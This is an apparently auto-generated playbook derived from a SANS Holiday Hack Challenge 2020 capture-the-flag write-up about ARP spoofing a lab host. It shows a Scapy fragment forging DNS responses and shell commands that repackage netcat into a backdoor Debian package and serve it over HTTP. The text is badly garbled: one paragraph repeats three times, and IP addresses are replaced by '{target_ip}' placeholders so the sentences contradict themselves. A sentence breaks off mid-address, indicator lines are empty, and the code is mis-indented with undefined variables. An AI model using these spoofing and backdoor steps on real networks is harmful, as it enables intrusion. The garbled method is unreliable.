# Objective 9 – ARP Shennanigans

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-569DFDECDE47CE2B`
> Repository: beta-j/SANS-Holiday-Hack-Challenge-2020
> Original path: OBJECTIVE 09 - ARP Shennanigans.md
> Source: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2020/blob/852cc6862fa2ff05ca75b8c80d0c1854915eb7a1/OBJECTIVE%2009%20-%20ARP%20Shennanigans.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** SANS Holiday Hack Challenge 2020
**Difficulty:** 

## Description

Go to the NetWars room on the roof and help Alabaster Snowball get access back to a host using ARP. Retrieve the document at /NORTH_POLE_Land_Use_Board_Meeting_Minutes.txt. Who recused herself from the vote described on the document?

## Concept

Go to the NetWars room on the roof and help Alabaster Snowball get access back to a host using ARP. Retrieve the document at /NORTH_POLE_Land_Use_Board_Meeting_Minutes.txt. Who recused herself from the vote described on the document?

## Objective

Reproduce the documented solution for Objective 9 – ARP Shennanigans and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PROCEDURE:
- PROCEDURE: (command 2)
- PROCEDURE: (command 3)

## Tools

netcat, python, file, tcpdump

## Phases

### analysis: PROCEDURE:

Well... judging juist by the sheer amount of hints we get for this objective; I’m guessing it’s going to be a tough one! Let’s start by following the hints. Running tcpdump -nni eth0. We see a number of ARP requests for {target_ip} from {target_ip} (which is the host we need to regain access to). At this point I’m guessing that {target_ip} is a malicious machine and that {target_ip} is trying to reach it to establish some kind of reverse shell. So maybe we can get {target_ip} to believe that we are 10.6.6

Documented artifact:
 an=None ns=None ar=None |>>>>

**Expected:** ~$ python3 –m http.server 80
...
~$ dpkg -x netcat-traditional_1.10-41.1ubuntu1_amd64.deb work
...
~$ mkdir work/DEBIAN
...
~$ dpkg-deb --build work/
...
~$ mv work.deb /home/guest/pub/jfrost/backdoor/suriv_amd64.deb

### analysis: PROCEDURE: (command 2)

Well... judging juist by the sheer amount of hints we get for this objective; I’m guessing it’s going to be a tough one! Let’s start by following the hints. Running tcpdump -nni eth0. We see a number of ARP requests for {target_ip} from {target_ip} (which is the host we need to regain access to). At this point I’m guessing that {target_ip} is a malicious machine and that {target_ip} is trying to reach it to establish some kind of reverse shell. So maybe we can get {target_ip} to believe that we are 10.6.6

```python
ipaddr_we_arp_spoofed = "{target_ip}"
eth = Ether(src="02:42:0a:06:00:02", dst="4c:24:57:ab:ed:84")
ip=IP(dst="{target_ip}", src="{target_ip}")
udp=UDP(dport=12773,sport=53)
    dns = DNS(
      id=packet[DNS].id,
      qd=packet[DNS].qd,
      aa=1,
      qr=1,
      ancount=1,
      an=DNSRR(rrname=packet[DNS].qd.qname, ttl=10, rdata=ipaddr)
    )
```

**Expected:** ~$ python3 –m http.server 80
...
~$ dpkg -x netcat-traditional_1.10-41.1ubuntu1_amd64.deb work
...
~$ mkdir work/DEBIAN
...
~$ dpkg-deb --build work/
...
~$ mv work.deb /home/guest/pub/jfrost/backdoor/suriv_amd64.deb

### analysis: PROCEDURE: (command 3)

Well... judging juist by the sheer amount of hints we get for this objective; I’m guessing it’s going to be a tough one! Let’s start by following the hints. Running tcpdump -nni eth0. We see a number of ARP requests for {target_ip} from {target_ip} (which is the host we need to regain access to). At this point I’m guessing that {target_ip} is a malicious machine and that {target_ip} is trying to reach it to establish some kind of reverse shell. So maybe we can get {target_ip} to believe that we are 10.6.6

Documented artifact:
>>>f=rdpcap(“/home/guest/outfile.pcap”)
>>>f.summary()
>>>f[IP].summary()

**Expected:** ~$ python3 –m http.server 80
...
~$ dpkg -x netcat-traditional_1.10-41.1ubuntu1_amd64.deb work
...
~$ mkdir work/DEBIAN
...
~$ dpkg-deb --build work/
...
~$ mv work.deb /home/guest/pub/jfrost/backdoor/suriv_amd64.deb

## Source

- Repository: `beta-j/SANS-Holiday-Hack-Challenge-2020`
- Path: `OBJECTIVE 09 - ARP Shennanigans.md`
- Commit: `852cc6862fa2ff05ca75b8c80d0c1854915eb7a1`
- URL: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2020/blob/852cc6862fa2ff05ca75b8c80d0c1854915eb7a1/OBJECTIVE%2009%20-%20ARP%20Shennanigans.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
